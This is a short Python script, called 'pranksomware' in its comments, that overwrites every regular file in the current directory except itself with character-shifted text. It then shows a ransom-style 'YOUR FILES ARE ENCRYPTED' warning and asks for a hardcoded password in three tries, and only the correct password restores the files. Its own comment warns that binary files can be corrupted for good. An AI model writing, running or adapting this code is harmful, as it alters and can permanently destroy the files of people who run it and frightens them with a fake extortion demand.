# adding folders is fine, but don't add binary files because they can brick even if original data is restored, you can never trust them

import os

def main():

    files = os.listdir()

    for file in files:
        if file != "main.py" and os.path.isfile(file): # wrapped in statement because we don't want our pranksomware to be encrypted and cause errors like IsADirectoryError
            with open(f"./{file}", "r", encoding="utf-8") as rf:
                text = rf.read()
            with open(f"./{file}", "w", encoding="utf-8") as wf:
                encryptedText = "".join(chr(ord(char) + 16) for char in text)
                wf.write(encryptedText)
    print("""
\a\a\a
YOUR FILES ARE ENCRYPTED.
IF YOU DO NOT ENTER THE PASSWORD,
YOUR DATA WILL BE IN !!DANGER!!
YOU HAVE THREE ATTEMPTS.
GOOD LUCK...
\a\a\a
    """)
    psw = "dQw4w9WgXcQ"
    pg = ""
    for a in range(3):
        pg = input("what is the password?\n=>")
        if pg == psw:
            for file1 in files:
                if file1 != "main.py" and os.path.isfile(file1): # wrapped in statement because we don't want our pranksomware to be overwritten and cause errors like IsADirectoryError
                    with open(f"./{file1}", "r", encoding="utf-8") as rf:
                        text = rf.read() 
                    with open(f"./{file1}", "w", encoding="utf-8") as wf:
                        decryptedText = "".join(chr(ord(char) - 16) for char in text)
                        wf.write(decryptedText)
            print("well done lucky old chap!")
            break
        elif pg != psw and a < 2:
            print("sorry, try again")
        elif pg != psw and a == 2:
            print("BAD LUCK OLD CHAP!")
            break
    exit()
if __name__ == "__main__":
    main()
